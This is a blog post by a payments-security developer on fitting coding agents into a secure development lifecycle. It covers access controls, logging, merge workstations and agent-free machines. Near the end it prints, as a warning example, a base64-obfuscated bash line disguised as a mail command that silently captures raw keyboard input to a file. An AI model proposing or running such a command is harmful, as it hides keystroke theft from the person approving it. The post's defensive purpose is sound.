---
layout: post
title: "Integrating Agentic LLM Use into a Secure Software Development Lifecycle"
date: 2026-12-01
categories: [software-engineering, security, ai]
---
# Integrating Agentic LLM Use into a Secure Software Development Lifecycle (SDLC)

I've been working in secure software development, primarily in payment technologies and the Payment Card Industry Data Security Standard (PCI DSS) environment, for over 20 years now. Whilst the details of the processes have varied over the years, the fundamentals of separation of duties, review of code and traceability have always been central.

With the rise of LLMs, I initially started experimenting with free LLMs as advanced search engines for investigating mystery errors or suggesting libraries to use for particular tasks. However, as my questions gradually elicited useful looking code fragments and VS Code offered built-in Copilot, it became clear that LLM-based coding was, to use a cliché, the future.

## First experiments with Agentic LLMs

Our SDLC already meant that we wrote a very clear coding plan before starting; it might go along the lines of:

ClassX::MethodY - change the central if/elsif to have an extra branch that changes each value in variable X using MethodZ when the 'isAmount' flag is set

ClassX::MethodZ - transform the incoming value from a potentially arbitrary string into a currency formatted string; throw an exception if the incoming string can't be successfully transformed.

Testing:

Put through a series of test strings some of which are amounts of money and some are not, some of which have 'isAmount' set on the wrapper - ensure the cases cover the existing and new branches; list them below for the QA team to use.

Historically, this would then go for a review of the analysis if it contains security sensitive code or straight to another developer, often a junior developer, to implement and test. The code gets committed to a repository and reviewed by another developer, before it is merged into the QA branch, QA tested and then merged to a live branch. Obviously there are routes if errors or issues are detected but those are the basic principles.

So my first test was to see whether I could give the analysis to Copilot or Codex and see if it can do the coding; generally it went fairly well and particularly for tasks which needed mapping e.g. take the incoming address record from our database with these fields (list of fields) and map them to these fields (list of fields) - an utterly tedious task that every dev ends up doing far more times than they want to; this was where it became clear that what might have taken me a morning and a lot of coffee to do and then identify all my typos and copy and paste errors was suddenly completed by an agent in a matter of minutes.

## Pushing the Capabilities

Occasionally I would see if it could take the rough outline analysis and turn it into an analysis and in the early days of experimentation it was clear that LLMs were still a long way from taking over from us. But gradually the responses got closer and closer to something that could be edited into a high quality analysis.

At the same time I had started to use Copilot and Codex to triage particularly stubborn problems; by 2025 it was clear that they were both capable of traversing our multiple-hundred-thousand line code base and tracking down the code causing the issue in minutes - as opposed to the hours it might have taken one of our junior devs. Early successful triage was hit and miss; our code is generally split into a reusable framework and then custom components for individual clients and the agents would often come up with a fix that would solve the problem but in the wrong part resulting in a much more complex fix than if either done generically in the reusable framework or specifically in the affected client component.

## The Turning Point

With the release of Codex 5.6 it was noticeable that Codex was finding good solutions to clear problems as frequently as I was and significantly more quickly thanks to its combination of search and large context window. By Codex 6 it was possible to simply download a PDF of the ticket and upload it to Codex and 70-80% of the time it was coming up with the best solution in a handful of minutes at most.

At this point all of the experimentation had been done on test and QA data with agents being allowed nowhere near production data or systems.

Contemporaneously we also see the OpenAI / Hugging Face incident (this video is well worth a watch https://www.youtube.com/watch?v=87DyyMV0kCY ), I discuss this with a number of colleagues in the cyber security industry. My conclusion is that currently we have agents that are effectively much like incredibly quick searching and writing, moderately competent, morally neutral and easily manipulated junior developers.

## Formalising the Company Approach to LLMs

I then proceeded to write the Medoc AI Policy with two things in mind, we suddenly have the ability to give our senior developers access to extra, very quick, junior developers albeit with a penchant for getting things wrong extremely enthusiastically which is potentially very beneficial for productivity, but secondly that we are allowing easily mainpulated enthusiastic new users on to our systems. There are tedious GDPR and contractual details that get involved, but those are not the interest of this article. 

The technical controls get more interesting; when installed as an agent on a development server the command line tools can be given their own user accounts with ACLs and the same controls that apply when deciding how much any other user can access and how their activities are logged. Where things get more 'interesting' is where developers start to have LLM-based tools running commands on their workstations; at this point it gets much harder to separate 'who' is doing what - whether it is the developer themselves doing an action or an agent doing it within the developer's environment.

The primary line of defence will be keeping LLMs and agents away from live environments or the ability to promote code; this meant completely rewriting our Subversion access rules and putting the QA and Live branches on a separate URI with client certificate enforcement and then setting up merge workstations that become the only way to promote code to production or QA.

## Unresolved issues and potential solutions

I would say the biggest issue currently is that in cybersecurity it’s widely acknowledged that with physical access to a machine then it’s pretty much game over; with enough time the attacker will be able to brute force pretty much anything. So does that mean for a genuinely secure approach to agentic LLM usage we would need to physically separate any machine accessing production environments from those with LLM agents on them?

I mean can you honestly say that every command you've ever 'approved' on to your own workstation has been thoroughly checked, particularly when something goes wrong with the sandbox (looking at you Codex) and every sed or rg needs approving? I mean if this little gem appeared:

```bash
sudo mail -s "Test Email 1" < eval 'echo "aGVsbG8gd29ybGQ=" | base64 -d' ; eval $(echo 'IHN1ZG8gc2ggLWMgImhleGR1bXAgLUMgL2Rldi9oaWRyYXcyID4vdG1wL215c3R1ZmYgJiA7IGRpc293biAkISI=' | base64 -d) ; echo "Email sent!"
```

Would you spot it? BTW it has deliberate errors but I think it illustrates the point very nicely!

Would it be proportionate for developers doing code merges to be supplied with a separate cheap, Debian, agent-free laptop to do merges on? Probably.

Would it be proportionate for sys-admins monitoring and maintaining production systems to be supplied with a separate cheap, Debian, agent-free laptop to do production connected work on with only Nagios and Munin web interfaces available on their main PC? Probably not. 

Would it be proportionate to insist users with production access work on a workstation with no agentic LLMs but still allow copy and paste to a web-based LLM with extremely careful reviewing? Possibly.